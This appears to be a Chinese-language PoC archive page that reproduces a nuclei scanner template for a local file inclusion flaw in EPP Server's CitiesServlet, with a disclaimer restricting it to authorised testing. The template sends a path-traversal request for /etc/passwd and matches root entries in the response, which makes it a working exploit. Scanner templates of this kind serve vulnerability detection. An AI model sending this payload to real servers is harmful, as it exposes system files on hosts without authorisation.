---
title: 'epp-server-lfi: EPP Server - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EPP Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/epp-server-lfi.yaml
biupoc_url: https://poc.biu.life/ti/03FB3lXlY_CKXGg6a2J9pnpVtcUcjk8hjhRYGRb_8zblptqzaQvmd2M3d28Ami_7680jJe2UXhFdKh0Gqhw9-pli42Om
references:
- https://github.com/projectdiscovery/nuclei-templates/commits?before=e63025fa738f207f08457c96b10b949c3ccf8372+35
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.scribd.com/document/750003702/nykaa
---

# epp-server-lfi: EPP Server - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/03FB3lXlY_CKXGg6a2J9pnpVtcUcjk8hjhRYGRb_8zblptqzaQvmd2M3d28Ami_7680jJe2UXhFdKh0Gqhw9-pli42Om) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EPP Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

servlet called "CitiesServlet" that handles HTTP GET requests, so the user-provided input, obtained from the country parameter, is directly concatenated with the "/cities/cities_" string to form the fileName, This means an attacker can manipulate the country parameter and potentially access arbitrary files on the server's file system

## PoC

```yaml
id: epp-server-lfi

info:
  name: EPP Server - Local File Inclusion
  author: DhiyaneshDK
  severity: high
  description: |
    servlet called "CitiesServlet" that handles HTTP GET requests, so the user-provided input, obtained from the country parameter, is directly concatenated with the "/cities/cities_" string to form the fileName, This means an attacker can manipulate the country parameter and potentially access arbitrary files on the server's file system
  reference:
    - https://hackcompute.com/hacking-epp-servers/
  metadata:
    max-request: 1
  tags: epp,cocca,registry,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cities?country=/../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b456713014b42f3982f9d9feee319e8027489581b2cbec2d09466ee2c105645d022100da63026103582d7e70c5a43e36b6f1c3e1167839ba567d0493a2bc645975172a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_epp-server-lfi-epp-server-local-file-inclusion.yaml`](../../pocs/2025/2025_epp-server-lfi-epp-server-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/epp-server-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?before=e63025fa738f207f08457c96b10b949c3ccf8372+35
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.scribd.com/document/750003702/nykaa
